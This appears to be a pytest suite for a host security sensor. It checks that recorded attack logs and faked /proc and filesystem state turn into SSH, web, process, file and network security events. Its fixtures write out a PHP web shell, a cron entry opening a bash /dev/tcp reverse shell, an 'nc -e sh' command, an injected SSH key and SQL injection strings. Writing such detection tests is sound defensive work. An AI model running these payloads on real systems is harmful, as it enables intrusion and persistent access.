"""AIR-sec stage 1: argus-sensor collectors and the hostsensor ingest parser.

Recorded attack logs (tests/fixtures/airsec) and synthetic /proc trees must turn into the right
SecurityEvents: one test group per source plus an end-to-end ingest through the API.
"""
from __future__ import annotations

import json
import os
import sys
from datetime import UTC, datetime
from pathlib import Path

import pytest
from sqlalchemy import select

REPO = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(REPO / 'sensor'))

from app.integrations.inbound import ParseContext, registry  # noqa: E402
from app.models import SecurityEvent, loads  # noqa: E402

from argus_sensor.collectors import files as files_mod  # noqa: E402
from argus_sensor.collectors import network as net_mod  # noqa: E402
from argus_sensor.collectors.nginx import NginxCollector, parse_access, parse_error  # noqa: E402
from argus_sensor.collectors.process import ProcessCollector  # noqa: E402
from argus_sensor.collectors.ssh import SSHCollector, parse_line  # noqa: E402
from argus_sensor.shipper import Shipper  # noqa: E402
from argus_sensor.tail import LogTailer  # noqa: E402

FIX = REPO / 'tests' / 'fixtures' / 'airsec'
NOW = datetime(2026, 12, 10, 13, 0, tzinfo=UTC)


def lines(name: str) -> list[str]:
    return (FIX / name).read_text().splitlines()


# ---------------------------------------------------------------- SSH


def test_ssh_bruteforce_log_becomes_failed_logins():
    events = [e for e in (parse_line(line, now=NOW) for line in lines('auth.log')) if e]
    failed = [e for e in events if e['action'] == 'auth.ssh.login.failed']
    success = [e for e in events if e['action'] == 'auth.ssh.login.success']
    assert len(failed) == 9  # 7 "Failed password"/"invalid" + max attempts + Invalid user line
    assert {e['actor'] for e in failed} == {'172.28.0.30'}
    root = [e for e in failed if e['fields']['user'] == 'root']
    assert len(root) == 6 and all(e['fields']['method'] in ('password', 'max_attempts') for e in root)
    assert any(e['fields'].get('invalid_user') and e['fields']['user'] == 'oracle' for e in failed)
    assert [e['fields']['user'] for e in success] == ['admin', 'deploy']
    assert success[0]['fields']['method'] == 'publickey' and success[0]['fields']['key_fingerprint'].startswith('SHA256:')
    assert success[1]['ts'].startswith('2026-12-10T12:02:00')  # RFC 3339 syslog prefix
    assert all(e['category'] == 'auth' and e['entity'] == 'target' for e in events)


def test_ssh_ignores_other_programs_and_garbage():
    assert parse_line('Dec 10 12:01:16 target CRON[2200]: Failed password for root from 1.2.3.4 port 1 ssh2', now=NOW) is None
    assert parse_line('not a syslog line', now=NOW) is None


def test_ssh_collector_tails_appended_lines(tmp_path):
    log = tmp_path / 'auth.log'
    log.write_text('Dec 10 12:00:00 target sshd[1]: Failed password for root from 10.0.0.1 port 1 ssh2\n')
    collector = SSHCollector(str(log))  # starts at the end, like tail -F
    assert collector.poll() == []
    with log.open('a') as fh:
        fh.write('Dec 10 12:00:01 target sshd[2]: Failed password for root from 10.0.0.2 port 2 ssh2\n')
    assert [e['actor'] for e in collector.poll()] == ['10.0.0.2']


# ---------------------------------------------------------------- nginx


def test_nginx_scan_and_sqli_requests():
    events = [e for e in (parse_access(line, host='target') for line in lines('access.log')) if e]
    assert len(events) == 11 and all(e['action'] == 'web.request' for e in events)
    scan = [e for e in events if e['fields']['status'] == 404]
    assert len(scan) == 4 and {e['actor'] for e in scan} == {'172.28.0.30'}
    sqli = [e for e in events if e['fields']['path'] == '/vulnerabilities/sqli/']
    assert len(sqli) == 3
    assert "' OR '1'='1" in sqli[0]['fields']['decoded_query'] and 'UNION ALL SELECT' in sqli[1]['fields']['decoded_query']
    assert sqli[0]['fields']['user_agent'].startswith('sqlmap/')
    shell = events[-1]
    assert shell['fields']['path'] == '/hackable/uploads/shell.php' and shell['fields']['query'] == 'cmd=id'
    assert shell['ts'] == '2026-12-10T12:05:02+00:00'


def test_nginx_error_log():
    events = [e for e in (parse_error(line, host='target') for line in lines('error.log')) if e]
    assert len(events) == 2
    assert events[0]['action'] == 'web.error' and events[0]['fields']['src_ip'] == '172.28.0.30' and events[0]['fields']['path'] == '/admin'
    assert events[0]['fields']['level'] == 'error'


def test_nginx_collector_reads_both_files(tmp_path):
    access, error = tmp_path / 'a.log', tmp_path / 'e.log'
    access.write_text('\n'.join(lines('access.log')[:3]) + '\n')
    error.write_text(lines('error.log')[0] + '\n')
    events = NginxCollector(str(access), str(error), host='target', from_start=True).poll()
    assert [e['action'] for e in events] == ['web.request'] * 3 + ['web.error']


# ---------------------------------------------------------------- tailer


def test_tailer_survives_rotation_and_partial_lines(tmp_path):
    log = tmp_path / 'x.log'
    log.write_text('old\n')
    tailer = LogTailer(str(log))
    assert tailer.read_lines() == []
    with log.open('a') as fh:
        fh.write('one\ntw')
    assert tailer.read_lines() == ['one']
    with log.open('a') as fh:
        fh.write('o\n')
    assert tailer.read_lines() == ['two']
    tailer.close()  # Windows cannot rename an open file; on Linux the tailer notices the inode change itself
    os.replace(log, tmp_path / 'x.log.1')
    log.write_text('after-rotate\n')
    assert tailer.read_lines() == ['after-rotate']


# ---------------------------------------------------------------- processes


def _proc(root: Path, pid: int, name: str, ppid: int, uid: int, exe: str, cmdline: str, start: int = 100) -> None:
    d = root / str(pid)
    (d / 'fd').mkdir(parents=True, exist_ok=True)
    (d / 'status').write_text(f'Name:\t{name}\nPPid:\t{ppid}\nUid:\t{uid}\t{uid}\t{uid}\t{uid}\n')
    (d / 'stat').write_text(f'{pid} ({name}) S {ppid} ' + ' '.join(['0'] * 17) + f' {start} 0 0\n')
    (d / 'cmdline').write_bytes(cmdline.replace(' ', '\0').encode() + b'\0')
    try:
        os.symlink(exe, d / 'exe')
    except OSError:
        pass


symlinks = pytest.mark.skipif(sys.platform == 'win32', reason='needs POSIX symlinks for /proc fakes')


@symlinks
def test_process_exec_with_parent_chain(tmp_path):
    proc, passwd = tmp_path / 'proc', tmp_path / 'passwd'
    passwd.write_text('root:x:0:0::/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\n')
    _proc(proc, 1, 'init', 0, 0, '/sbin/init', '/sbin/init')
    _proc(proc, 100, 'php-fpm8.2', 1, 0, '/usr/sbin/php-fpm8.2', 'php-fpm: master process')
    _proc(proc, 101, 'php-fpm8.2', 100, 33, '/usr/sbin/php-fpm8.2', 'php-fpm: pool www')
    collector = ProcessCollector(str(proc), passwd=str(passwd), host='target', ignore_pids=set())
    assert collector.poll() == []  # baseline
    _proc(proc, 4242, 'sh', 101, 33, '/usr/bin/dash', 'sh -c id')
    events = collector.poll()
    assert len(events) == 1
    ev = events[0]
    assert ev['action'] == 'process.exec' and ev['category'] == 'process'
    assert ev['actor'] == 'www-data' and ev['entity'] == 'target:4242:/usr/bin/dash'
    f = ev['fields']
    assert f['is_shell'] is True and f['cmdline'] == 'sh -c id' and f['parent_name'] == 'php-fpm8.2' and f['parent_user'] == 'www-data'
    assert f['chain'] == ['101:php-fpm8.2:www-data', '100:php-fpm8.2:root', '1:init:root']
    assert collector.poll() == []  # reported once


@symlinks
def test_process_pid_reuse_is_a_new_process(tmp_path):
    proc = tmp_path / 'proc'
    _proc(proc, 1, 'init', 0, 0, '/sbin/init', '/sbin/init')
    _proc(proc, 50, 'sleep', 1, 0, '/bin/sleep', 'sleep 1', start=10)
    collector = ProcessCollector(str(proc), passwd=str(tmp_path / 'none'), ignore_pids=set())
    collector.poll()
    _proc(proc, 50, 'nc', 1, 0, '/bin/nc', 'nc -e sh 1.2.3.4 4444', start=99)
    (proc / '50' / 'exe').unlink()
    os.symlink('/bin/nc', proc / '50' / 'exe')
    assert [e['fields']['name'] for e in collector.poll()] == ['nc']


# ---------------------------------------------------------------- files


def test_file_changes_webroot_cron_and_ssh_keys(tmp_path):
    root = tmp_path / 'fs'
    for d in ('var/www/html/hackable/uploads', 'var/spool/cron/crontabs', 'root/.ssh', 'etc'):
        (root / d).mkdir(parents=True)
    (root / 'var/spool/cron/crontabs/root').write_text('# m h dom mon dow command\n0 3 * * * /usr/local/bin/backup\n')
    (root / 'root/.ssh/authorized_keys').write_text('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOv3pQ0eK0Bq8lTn6l7vZ0cS6w8X4xq0m1nYb5Jc3dQk admin@laptop\n')
    collector = files_mod.FileCollector(['/var/www', '/var/spool/cron', '/root/.ssh', '/etc'], root=str(root), host='target')
    assert collector.poll() == []

    (root / 'var/www/html/hackable/uploads/shell.php').write_text('<?php system($_GET["cmd"]); ?>')
    with (root / 'var/spool/cron/crontabs/root').open('a') as fh:
        fh.write('* * * * * /bin/bash -c "bash -i >& /dev/tcp/172.28.0.30/4445 0>&1"\n')
    attacker_key = 'ssh-rsa ' + 'A' * 40 + 'B3NzaC1yc2EAAAADAQABAAABAQC7' + 'x' * 60 + ' attacker@kali'
    with (root / 'root/.ssh/authorized_keys').open('a') as fh:
        fh.write(attacker_key + '\n')
    events = collector.poll()
    by_path = {(e['action'], e['fields']['path']): e for e in events}

    shell = by_path[('file.modify', '/var/www/html/hackable/uploads/shell.php')]
    assert shell['fields']['change'] == 'created' and shell['fields']['label'] == 'webroot' and shell['fields']['extension'] == '.php'
    assert len(shell['fields']['sha256']) == 64 and shell['severity'] == 'medium'

    cron = by_path[('file.modify', '/var/spool/cron/crontabs/root')]
    assert cron['fields']['change'] == 'modified' and cron['fields']['label'] == 'cron'
    assert cron['fields']['added_lines'] == ['* * * * * /bin/bash -c "bash -i >& /dev/tcp/172.28.0.30/4445 0>&1"']

    keys = by_path[('file.modify', '/root/.ssh/authorized_keys')]
    assert keys['fields']['label'] == 'ssh_keys' and keys['fields']['added_lines'] == [attacker_key]
    added = by_path[('auth.ssh.key.added', '/root/.ssh/authorized_keys')]
    assert added['fields']['account'] == 'root' and added['fields']['key_comment'] == 'attacker@kali'
    assert added['fields']['key_line'] == attacker_key
    assert collector.poll() == []

    (root / 'var/www/html/hackable/uploads/shell.php').unlink()
    deleted = collector.poll()
    assert [(e['fields']['change'], e['fields']['path']) for e in deleted] == [('deleted', '/var/www/html/hackable/uploads/shell.php')]


def test_ssh_fingerprint_matches_openssh_format():
    import base64
    import hashlib

    blob = b'\x00\x00\x00\x0bssh-ed25519' + b'\x00\x00\x00\x20' + bytes(range(32))
    line = 'ssh-ed25519 ' + base64.b64encode(blob).decode() + ' me@host'
    expected = 'SHA256:' + base64.b64encode(hashlib.sha256(blob).digest()).decode().rstrip('=')
    assert files_mod.ssh_fingerprint(line) == expected


# ---------------------------------------------------------------- network

TCP_HEADER = '  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n'


def _tcp_row(i: int, local: str, remote: str, state: str, uid: int, inode: int) -> str:
    return f'   {i}: {local} {remote} {state} 00000000:00000000 00:00000000 00000000 {uid:>5}        0 {inode} 1 0000000000000000 20 4 30 10 -1\n'


@symlinks
def test_network_outbound_and_listen(tmp_path):
    proc = tmp_path / 'proc'
    (proc / 'net').mkdir(parents=True)
    _proc(proc, 1, 'init', 0, 0, '/sbin/init', '/sbin/init')
    _proc(proc, 80, 'nginx', 1, 0, '/usr/sbin/nginx', 'nginx: master')
    os.symlink('socket:[1000]', proc / '80' / 'fd' / '6')
    base = TCP_HEADER + _tcp_row(0, '00000000:0050', '00000000:0000', '0A', 0, 1000)  # 0.0.0.0:80 LISTEN
    (proc / 'net' / 'tcp').write_text(base)
    collector = net_mod.NetworkCollector(str(proc), host='target')
    assert collector.poll() == []

    _proc(proc, 4300, 'bash', 4242, 33, '/usr/bin/bash', 'bash -i')
    os.symlink('socket:[2000]', proc / '4300' / 'fd' / '0')
    _proc(proc, 4400, 'nc', 1, 0, '/bin/nc', 'nc -lvp 31337')
    os.symlink('socket:[3000]', proc / '4400' / 'fd' / '3')
    rows = base
    rows += _tcp_row(1, '0A001CAC:B5C2', '1E001CAC:115C', '01', 33, 2000)  # 172.28.0.10:46530 -> 172.28.0.30:4444
    rows += _tcp_row(2, '00000000:7A69', '00000000:0000', '0A', 0, 3000)  # 0.0.0.0:31337 LISTEN
    rows += _tcp_row(3, '0A001CAC:0050', '1E001CAC:A000', '01', 0, 1001)  # inbound to :80 - not outbound
    rows += _tcp_row(4, '0100007F:9000', '0100007F:1F90', '01', 0, 1002)  # loopback
    (proc / 'net' / 'tcp').write_text(rows)
    events = {e['action']: e for e in collector.poll()}
    assert set(events) == {'net.connect.outbound', 'net.listen'}
    out = events['net.connect.outbound']['fields']
    assert out['dst_ip'] == '172.28.0.30' and out['dst_port'] == 4444 and out['pid'] == 4300 and out['is_shell'] is True
    assert out['process_name'] == 'bash' and out['ppid'] == 4242
    listen = events['net.listen']['fields']
    assert listen['local_port'] == 31337 and listen['process_name'] == 'nc'


def test_proc_net_ipv6_decoding():
    text = TCP_HEADER + _tcp_row(0, '0000000000000000FFFF00000A001CAC:0050', '0000000000000000FFFF00001E001CAC:115C', '01', 0, 5)
    rows = net_mod.parse_proc_net(text, v6=True)
    assert rows[0]['local_ip'] == '172.28.0.10' and rows[0]['remote_ip'] == '172.28.0.30' and rows[0]['remote_port'] == 4444


# ---------------------------------------------------------------- shipper


class FakeClock:
    def __init__(self):
        self.t = 0.0

    def __call__(self):
        return self.t


def test_shipper_batches_by_size_and_time():
    sent = []
    clock = FakeClock()
    shipper = Shipper('http://argus:8080', 'k', post=lambda url, body, headers: sent.append((url, json.loads(body), headers)) or 200, clock=clock)
    shipper.add([{'id': str(i)} for i in range(450)])
    assert shipper.due()
    assert shipper.maybe_flush() == 200 and shipper.maybe_flush() == 200
    assert not shipper.due()  # 50 left, interval not reached
    clock.t += 1.0
    assert shipper.maybe_flush() == 50
    url, body, headers = sent[0]
    assert url == 'http://argus:8080/api/v1/ingest/hostsensor' and headers['X-API-Key'] == 'k' and len(body['events']) == 200


def test_shipper_buffers_while_server_down_and_bounds_memory():
    status = {'code': 503}
    clock = FakeClock()
    shipper = Shipper('http://argus', 'k', buffer=1000, post=lambda *a: status['code'], clock=clock)
    shipper.add([{'id': str(i)} for i in range(1200)])
    assert len(shipper.buffer) == 1000 and shipper.dropped == 200
    assert shipper.flush() == 0 and len(shipper.buffer) == 1000  # failed batch is put back
    assert list(shipper.buffer)[0]['id'] == '200'  # oldest kept first
    assert not shipper.due()  # backing off
    clock.t += 60
    status['code'] = 200
    delivered = 0
    while shipper.buffer:
        delivered += shipper.flush()
    assert delivered == 1000


def test_shipper_unreachable_server_is_not_fatal():
    def boom(*_):
        raise ConnectionRefusedError()

    shipper = Shipper('http://argus', 'k', post=boom)
    shipper.add([{'id': '1'}])
    assert shipper.flush() == 0 and len(shipper.buffer) == 1


# ---------------------------------------------------------------- parser + ingest


def _sensor_events() -> list[dict]:
    events = [e for e in (parse_line(line, now=NOW) for line in lines('auth.log')) if e]
    events += [e for e in (parse_access(line, host='target') for line in lines('access.log')) if e]
    events += [e for e in (parse_error(line, host='target') for line in lines('error.log')) if e]
    return events


def test_parser_example_and_vocabulary():
    parser = registry.get('hostsensor')
    payload = json.loads((REPO / parser.example).read_text())
    ctx = ParseContext(tenant_id='t', source='hostsensor')
    drafts = parser.parse(payload, ctx)
    assert ctx.errors == [] and [d.action for d in drafts] == ['auth.ssh.login.failed', 'web.request', 'process.exec']
    ssh, web, proc = drafts
    assert ssh.source == 'hostsensor' and ssh.category == 'auth' and ssh.actor == '172.28.0.30' and ssh.external_id == 'target:ex-1'
    assert ssh.metadata['user'] == 'root' and ssh.metadata['host'] == 'target' and ssh.metadata['sensor_id'] == 'target'
    assert web.category == 'web' and web.metadata['status'] == 200 and "OR '1'='1" in web.metadata['decoded_query']
    assert proc.category == 'process' and proc.metadata['is_shell'] is True and proc.metadata['chain'][0].startswith('4100:')
    assert ssh.occurred_at == datetime(2026, 12, 10, 12, 1, 11, tzinfo=UTC)


def test_parser_rejects_unknown_actions_and_drops_unlisted_fields():
    parser = registry.get('hostsensor')
    ctx = ParseContext(tenant_id='t', source='hostsensor')
    drafts = parser.parse({'events': [{'id': '1', 'action': 'evil.action'}, {'action': 'web.request'},
                                      {'id': '3', 'action': 'net.listen', 'severity': 'bogus', 'fields': {'local_port': 22, 'password': 'x', 'junk': 1}}]}, ctx)
    assert len(drafts) == 1 and len(ctx.errors) == 2
    assert drafts[0].severity == 'low' and drafts[0].metadata.get('local_port') == 22 and 'password' not in drafts[0].metadata
    assert 'junk' not in drafts[0].metadata


def test_end_to_end_ingest_of_recorded_attack_logs(owner, ingest_key, db):
    client, _ = owner
    events = _sensor_events()
    payload = {'sensor': {'host': 'target', 'id': 'target', 'version': '0.1.0'}, 'events': events}
    response = client.post('/api/v1/ingest/hostsensor', json=payload, headers={'X-API-Key': ingest_key})
    assert response.status_code == 200, response.text
    body = response.json()
    assert body['accepted'] == len(events) == 24 and body['error_count'] == 0
    again = client.post('/api/v1/ingest/hostsensor', json=payload, headers={'X-API-Key': ingest_key}).json()
    assert again['accepted'] == 0 and again['duplicates'] == len(events)  # sensor retries are idempotent

    rows = db.execute(select(SecurityEvent).where(SecurityEvent.source == 'hostsensor')).scalars().all()
    actions = sorted({r.action for r in rows})
    assert actions == ['auth.ssh.login.failed', 'auth.ssh.login.success', 'web.error', 'web.request']
    failed = [r for r in rows if r.action == 'auth.ssh.login.failed']
    assert len(failed) == 9 and {r.actor for r in failed} == {'172.28.0.30'} and {r.category for r in failed} == {'auth'}
    sqli = [r for r in rows if r.action == 'web.request' and 'sqli' in loads(r.metadata_json).get('path', '')]
    assert len(sqli) == 3 and all(loads(r.metadata_json)['user_agent'].startswith('sqlmap') for r in sqli)
    assert all(r.occurred_at is not None for r in rows)
